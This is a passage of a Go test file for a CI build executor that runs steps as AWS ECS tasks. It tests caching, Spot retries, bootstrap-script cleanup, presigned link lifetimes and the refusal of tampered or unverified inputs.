	if entry, err := second.ws().Stat(context.Background(), "dist"); err != nil || entry.Kind != workspace.Folder {
		t.Errorf("readers see %+v, %v; want the restored folder", entry, err)
	}
}

func TestCacheMissesWhenAnInputChanges(t *testing.T) {
	h := newHarness(t, cacheOn())
	h.seedFile("src/a.txt", "A")
	wantState(t, h.execute(), "succeeded")

	second := newHarness(t, cacheOn())
	second.store = h.store
	second.runID = 6
	second.seedFile("src/a.txt", "A, changed")
	second.executeAs(6)
	if len(second.ecs.runCalls) != 1 {
		t.Error("a changed input reused the cache")
	}
}

func TestCacheIsSkippedForAnInputItCannotIdentify(t *testing.T) {
	h := newHarness(t, cacheOn())
	h.seedFile("src/a.txt", "A")
	key := h.ws().FileKey("src/a.txt")
	obj := h.store.objects[key]
	obj.kms = true
	h.store.objects[key] = obj
	wantState(t, h.execute(), "succeeded")
	for key := range h.store.objects {
		if strings.HasPrefix(key, "yd/cache/") {
			t.Errorf("an output was cached despite an unsound input: %s", key)
		}
	}
	if !strings.Contains(h.lines(), "not cached") || !strings.Contains(h.lines(), "KMS") {
		t.Errorf("the log does not say why:\n%s", h.lines())
	}
}

func TestCacheKeyIgnoresTheRunNumberButNotTheCode(t *testing.T) {
	key := func(mod func(*harness)) string {
		h := newHarness(t, cacheOn(), mod)
		h.execute()
		for k := range h.store.objects {
			if strings.HasPrefix(k, "yd/cache/") {
				return strings.Split(k, "/")[2]
			}
		}
		return ""
	}
	base := key(func(*harness) {})
	if base == "" {
		t.Fatal("nothing cached")
	}
	if other := key(func(h *harness) { h.step.Code = "echo different\n" }); other == base {
		t.Error("changed code, same key")
	}
	if other := key(func(h *harness) { h.step.Image = "node:22.1-alpine" }); other == base {
		t.Error("changed image, same key")
	}
	if other := key(func(h *harness) { h.step.Env = map[string]string{"API": "https://other"} }); other == base {
		t.Error("changed env, same key")
	}
	if other := key(func(h *harness) { h.vars = map[string]string{"api_url": "x"} }); other == base {
		t.Error("changed var, same key")
	}
}

func TestAnEnvNameYumdrakeReservesIsRefusedBeforeAnythingStarts(t *testing.T) {
	for _, name := range []string{"YD_RUN", "AWS_SECRET_ACCESS_KEY"} {
		h := newHarness(t, func(h *harness) { h.step.Env = map[string]string{name: "x"} })
		out := h.execute()
		wantState(t, out, "failed")
		if len(h.ecs.runCalls) != 0 || !strings.Contains(out.FailureShort, name) {
			t.Errorf("%s: failure %q, calls %d", name, out.FailureShort, len(h.ecs.runCalls))
		}
	}
}

func TestOnlySpotCodesAreRetried(t *testing.T) {
	for _, code := range []ecstypes.TaskStopCode{ecstypes.TaskStopCodeInfrastructureHealth, ecstypes.TaskStopCodeServiceSchedulerInitiated} {
		t.Run(string(code), func(t *testing.T) {
			h := newHarness(t)
			h.ecs.scripts = []script{{stopCode: code, reason: "something else"}, exited(0)}
			out := h.execute()
			wantState(t, out, "failed")
			if len(h.ecs.runCalls) != 1 || !strings.Contains(out.FailureShort, string(code)) {
				t.Errorf("RunTask calls = %d, failure = %q: a stop that is not Spot was retried", len(h.ecs.runCalls), out.FailureShort)
			}
		})
	}
}

func TestACancelBetweenSpotAttemptsStopsTheRetries(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{spotInterrupted(), exited(0)}
	h.ecs.onDescribe = func(task *fakeTask) {
		if task.describes >= task.polls { // the interrupted task is seen stopped
			h.env.SetCancel(true)
		}
	}
	out := h.execute()
	wantState(t, out, "cancelled")
	if len(h.ecs.runCalls) != 1 {
		t.Errorf("RunTask calls = %d: a task was started after the cancel", len(h.ecs.runCalls))
	}
}

func TestATakeoverAfterEcsForgotTheTaskEndsUnknown(t *testing.T) {
	h := newHarness(t)
	h.pre = []store.Op{{Name: "run-task", Key: "run-task:77:0", State: "done", Result: []byte(`{"task_arn":"arn:aws:ecs:eu-west-1:111111111111:task/yd-builds/gone"}`)}}
	h.ecs.forget = true
	out := h.execute()
	wantState(t, out, "unknown")
	if len(h.ecs.runCalls) != 0 {
		t.Errorf("RunTask calls = %d: a second task was started blind", len(h.ecs.runCalls))
	}
}

func TestTheStoppedTaskListingIsLimitedToTheTaskFamily(t *testing.T) {
	h := newHarness(t)
	wantState(t, h.execute(), "succeeded")
	var family string
	for name := range h.ecs.defs {
		family = name
	}
	byTag, stopped := 0, 0
	for _, call := range h.ecs.listCalls {
		switch {
		case call.StartedBy != nil:
			byTag++
			if call.Family != nil || call.DesiredStatus != "" {
				t.Errorf("startedBy must be the only filter of its call: %+v", call)
			}
		case call.DesiredStatus == ecstypes.DesiredStatusStopped:
			stopped++
			if aws.ToString(call.Family) != family {
				t.Errorf("the stopped listing has family %q, want %q", aws.ToString(call.Family), family)
			}
		}
	}
	if byTag == 0 || stopped == 0 {
		t.Fatalf("listings: %d by tag, %d stopped", byTag, stopped)
	}
}

func TestTheExecutorNeedsTheRunnersRegion(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.region = "" })
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureDetail, "AWS_REGION") || len(h.ecs.runCalls) != 0 {
		t.Errorf("failure = %q / %q", out.FailureShort, out.FailureDetail)
	}
}

func TestTheBootstrapScriptIsDeletedOnceTheTaskHasFetchedIt(t *testing.T) {
	t.Run("after the task is seen running for a poll, not before", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{{polls: 6, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited, produce: true}}
		var seen []int // the number of bootstrap scripts at each look at the task
		h.ecs.onDescribe = func(*fakeTask) { seen = append(seen, len(h.store.bootstraps())) }
		wantState(t, h.execute(), "succeeded")
		if len(seen) < 4 || seen[0] != 1 || seen[len(seen)-1] != 0 {
			t.Fatalf("scripts in the workspace at each poll: %v", seen)
		}
		if seen[1] != 1 || seen[2] != 0 {
			t.Errorf("the script goes after the task was seen running at two polls, not sooner or later: %v", seen)
		}
	})
	t.Run("on every way a step can end", func(t *testing.T) {
		cases := map[string]script{
			"a failing code": exited(2), "a refused start": {refuse: true}, "no task started": {startFailure: "no capacity"},
		}
		for name, s := range cases {
			t.Run(name, func(t *testing.T) {
				h := newHarness(t)
				h.ecs.scripts = []script{s}
				h.execute()
				if left := h.store.bootstraps(); len(left) != 0 {
					t.Errorf("left in the workspace: %v", left)
				}
			})
		}
		t.Run("a timeout", func(t *testing.T) {
			h := newHarness(t, func(h *harness) { h.timeout = time.Minute })
			h.ecs.scripts = []script{{polls: 100000, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited}}
			h.ecs.ignoreStop = true // the task cannot be stopped: the step ends unknown
			h.execute()
			if left := h.store.bootstraps(); len(left) != 0 {
				t.Errorf("left in the workspace: %v", left)
			}
		})
		t.Run("a cache hit", func(t *testing.T) {
			h := newHarness(t, cacheOn())
			h.store.set("yd/runs/5/web/steps/77-0-0/bootstrap.sh", []byte("an earlier attempt's"))
			wantState(t, h.execute(), "succeeded")
			wantState(t, func() queue.Outcome {
				second := newHarness(t, cacheOn())
				second.store = h.store
				second.store.set("yd/runs/6/web/steps/77-0-0/bootstrap.sh", []byte("an earlier attempt's"))
				return second.executeAs(6)
			}(), "succeeded")
			if left := h.store.bootstraps(); len(left) != 0 {
				t.Errorf("left in the workspace: %v", left)
			}
		})
	})
	t.Run("a failed deletion only warns and is tried again", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{{polls: 6, exit: exitOf(0), stopCode: ecstypes.TaskStopCodeEssentialContainerExited, produce: true}}
		failures := 2
		h.store.failDelete = func() error {
			if failures > 0 {
				failures--
				return refusal(403, "AccessDenied")
			}
			return nil
		}
		wantState(t, h.execute(), "succeeded")
		if left := h.store.bootstraps(); len(left) != 0 || failures != 0 {
			t.Errorf("left %v, failures not used up: %d", left, failures)
		}
		if !strings.Contains(h.lines(), "warn: The task's start-up script could not be deleted from the workspace (AccessDenied)") {
			t.Errorf("no warning:\n%s", h.lines())
		}
	})
}

func TestASpotRetryDeletesTheOldScriptBeforeItWritesAFreshOne(t *testing.T) {
	h := newHarness(t)
	h.ecs.scripts = []script{spotInterrupted(), exited(0)}
	var atRun [][]string
	h.ecs.onRun = func() { atRun = append(atRun, h.store.bootstraps()) }
	wantState(t, h.execute(), "succeeded")
	if len(h.ecs.runCalls) != 2 {
		t.Fatalf("RunTask calls = %d", len(h.ecs.runCalls))
	}
	if len(atRun) != 2 || len(atRun[0]) != 1 || len(atRun[1]) != 1 || atRun[0][0] == atRun[1][0] {
		t.Errorf("scripts in the workspace at each start: %v; want one each time, a different one", atRun)
	}
	first := h.ecs.runCalls[0].Overrides.ContainerOverrides[0].Command[0]
	second := h.ecs.runCalls[1].Overrides.ContainerOverrides[0].Command[0]
	if first == second {
		t.Error("the second task got the first one's link")
	}
}

func TestATakeoverThatStartsAFreshTaskDeletesWhatTheEarlierAttemptLeft(t *testing.T) {
	h := newHarness(t)
	h.store.set("yd/runs/5/web/steps/77-0-0/bootstrap.sh", []byte("left by attempt 0, whose links are still live"))
	var atRun []string
	h.ecs.onRun = func() { atRun = h.store.bootstraps() }
	wantState(t, h.execute(), "succeeded")
	if len(atRun) != 1 || atRun[0] != "yd/runs/5/web/steps/77-1-0/bootstrap.sh" {
		t.Errorf("scripts at the start of the new task: %v", atRun)
	}
}

func TestOnlyTheBootstrapLinkIsShortLived(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.timeout = 2 * time.Hour })
	wantState(t, h.execute(), "succeeded")
	boot := h.presign.ttls["yd/runs/5/web/steps/77-1-0/bootstrap.sh"]
	if boot != bootstrapLinkLife {
		t.Errorf("the bootstrap link lives %s, want %s", boot, bootstrapLinkLife)
	}
	if put := h.presign.ttls["yd/runs/5/web/dirs/dist.tgz"]; put != 2*time.Hour+linkMargin {
		t.Errorf("an upload link lives %s", put)
	}
}

func TestATaskThatCannotFetchItsScriptIsStartedOnceMore(t *testing.T) {
	zero := 0
	t.Run("a late start is retried once, with no Spot retry used", func(t *testing.T) {
		h := newHarness(t, func(h *harness) { h.step.RetriesOnInterruption = &zero })
		h.ecs.scripts = []script{exited(96), exited(0)}
		wantState(t, h.execute(), "succeeded")
		values := startedByValues(h)
		if len(values) != 2 || values[0] == values[1] {
			t.Errorf("startedBy values = %v", values)
		}
		if !strings.Contains(h.lines(), "warn: The task could not fetch its start-up script") {
			t.Errorf("no warning:\n%s", h.lines())
		}
	})
	t.Run("the second failure ends the step", func(t *testing.T) {
		h := newHarness(t)
		h.ecs.scripts = []script{exited(96), exited(96), exited(0)}
		out := h.execute()
		wantState(t, out, "failed")
		if len(h.ecs.runCalls) != 2 || !strings.Contains(out.FailureShort, "could not fetch its start-up script") {
			t.Errorf("calls = %d, failure = %q", len(h.ecs.runCalls), out.FailureShort)
		}
	})
}

func TestTheResultPinsEachKeptOutput(t *testing.T) {
	h := newHarness(t)
	out := h.execute()
	wantState(t, out, "succeeded")
	var result Result
	if err := json.Unmarshal(out.Result, &result); err != nil {
		t.Fatal(err)
	}
	stored, _ := h.store.get("yd/runs/5/web/dirs/dist.tgz")
	want := KeptOutput{Path: "dist", Kind: "folder", ETag: etagOf(stored), Size: int64(len(stored))}
	if len(result.KeptOutputs) != 1 || result.KeptOutputs[0] != want {
		t.Errorf("kept outputs = %+v, want [%+v]", result.KeptOutputs, want)
	}
}

func TestAnOutputThatChangesBeforeItIsCachedIsNotCachedAndFailsTheStep(t *testing.T) {
	h := newHarness(t, cacheOn())
	h.store.onCopy = func(m *memStore, from string) {
		if strings.Contains(from, "/runs/") {
			m.set(from, []byte("swapped by someone else"))
		}
	}
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "the kept output dist changed after the code finished" {
		t.Errorf("failure = %q", out.FailureShort)
	}
	if !strings.Contains(h.lines(), "warn: the output changed after the step finished; it is not cached") {
		t.Errorf("no warning:\n%s", h.lines())
	}
	for key := range h.store.objects {
		if strings.HasPrefix(key, "yd/cache/") {
			t.Errorf("cached despite the change: %s", key)
		}
	}
}

func TestACachedOutputThatIsIncompleteAfterTheRestoreRunsTheCode(t *testing.T) {
	h := newHarness(t, cacheOn())
	wantState(t, h.execute(), "succeeded")

	second := newHarness(t, cacheOn())
	second.store = h.store
	second.runID = 6
	h.store.afterCopy = func(m *memStore, to string) {
		if strings.Contains(to, "/runs/6/") {
			m.remove(to) // gone again before the step looks
		}
	}
	wantState(t, second.executeAs(6), "succeeded")
	if len(second.ecs.runCalls) != 1 {
		t.Errorf("RunTask calls = %d: an incomplete restore was taken for a hit", len(second.ecs.runCalls))
	}
	if !strings.Contains(second.lines(), "The cached output is incomplete; the code runs.") {
		t.Errorf("log:\n%s", second.lines())
	}
}

func TestAReusedOutputIsPinnedToo(t *testing.T) {
	h := newHarness(t, cacheOn())
	wantState(t, h.execute(), "succeeded")
	second := newHarness(t, cacheOn())
	second.store = h.store
	second.runID = 6
	out := second.executeAs(6)
	wantState(t, out, "succeeded")
	var result Result
	_ = json.Unmarshal(out.Result, &result)
	if !result.Reused || len(result.KeptOutputs) != 1 || result.KeptOutputs[0].ETag == "" || result.KeptOutputs[0].Path != "dist" {
		t.Errorf("result = %+v", result)
	}
}

// ---- inputs are held to what the step that made them confirmed ----

func noTaskStarted(t *testing.T, h *harness) {
	t.Helper()
	if len(h.ecs.runCalls) != 0 {
		t.Errorf("a task was started with an input that is not verified")
	}
}

func TestAnInputSwappedAfterItsStepFinishedIsRefusedBeforeAnyTask(t *testing.T) {
	h := newHarness(t)
	h.seedFile("src/a.txt", "A")
	h.store.set(h.ws().FileKey("src/a.txt"), []byte("swapped by somebody"))
	out := h.execute()
	wantState(t, out, "failed")
	if !strings.Contains(out.FailureShort, "the workspace entry src/a.txt changed after the step that made it finished") {
		t.Errorf("failure = %q", out.FailureShort)
	}
	noTaskStarted(t, h)
}

func TestAnInputWithNoRecordOfItsProducerIsRefusedBeforeAnyTask(t *testing.T) {
	h := newHarness(t)
	h.seedFile("src/a.txt", "A")
	delete(h.env.LegResults, "make-src-a.txt/web")
	out := h.execute()
	wantState(t, out, "failed")
	if out.FailureShort != "cannot verify src/a.txt: no step that writes it succeeded in this run" {
		t.Errorf("failure = %q", out.FailureShort)
	}
	noTaskStarted(t, h)
}

// Steps that a when keeps apart may write one folder: only the one that ran for
// the service counts, whether or not the needs put them in an order.
func TestAnInputSeveralStepsCanWriteIsReadFromTheOneThatRan(t *testing.T) {
	writers := []string{"checkout-admin", "checkout-app", "checkout-mobile"}
	for _, chained := range []bool{false, true} {
		for _, ran := range writers {
			t.Run(fmt.Sprintf("chained=%v ran=%s", chained, ran), func(t *testing.T) {
				h := newHarness(t)
				h.writersOfOneFolder("src/app", writers, chained, ran)
				wantState(t, h.execute(), "succeeded")
			})
		}
	}
}

func TestAnInputTwoUnorderedStepsBothWroteIsRefusedAndTheStepsAreNamed(t *testing.T) {
	h := newHarness(t)
	h.writersOfOneFolder("src/app", []string{"checkout-admin", "checkout-app", "checkout-mobile"}, false, "checkout-admin", "checkout-mobile")
	out := h.execute()
	wantState(t, out, "failed")
	const want = `cannot verify src/app: steps "checkout-admin" and "checkout-mobile" both wrote it and neither waits for the other; make one need the other`
	if out.FailureShort != want {
		t.Errorf("failure = %q, want %q", out.FailureShort, want)
	}
	noTaskStarted(t, h)
}

func TestOfTwoOrderedStepsThatBothWroteAnInputTheLastOneCounts(t *testing.T) {
	h := newHarness(t)
	h.writersOfOneFolder("src/app", []string{"first", "last"}, true, "first", "last")
	h.env.LegResults["first/web"] = []byte(`{"kept_outputs":[{"path":"src/app","kind":"folder","etag":"\"older\"","size":1}]}`)
	wantState(t, h.execute(), "succeeded")
}

func TestAtTheRootOnlyEntriesOfStepsItNeedsAreGiven(t *testing.T) {
	h := newHarness(t, func(h *harness) { h.step.Path = "" })
	h.seedFile("mine.txt", "A")
	h.store.set(h.ws().FileKey("parallel.txt"), []byte("written by a step this one does not wait for"))
	h.recordProducer("parallel.txt", workspace.File, h.ws().FileKey("parallel.txt"), false)
	wantState(t, h.execute(), "succeeded")
	script := h.store.written["yd/runs/5/web/steps/77-1-0/bootstrap.sh"]
	if !strings.Contains(string(script), "files/mine.txt") || strings.Contains(string(script), "parallel.txt") {
		t.Errorf("script:\n%s", script)
	}
}

func TestEveryInputLinkIsSignedForTheVerifiedObject(t *testing.T) {
	h := newHarness(t)
	h.seedFile("src/a.txt", "A")
	wantState(t, h.execute(), "succeeded")
	at, ok := h.presign.pinned[h.ws().FileKey("src/a.txt")]
	if !ok || at.ETag != etagOf([]byte("A")) {
		t.Fatalf("pinned links = %+v, want src/a.txt signed for its recorded ETag", h.presign.pinned)
	}
}
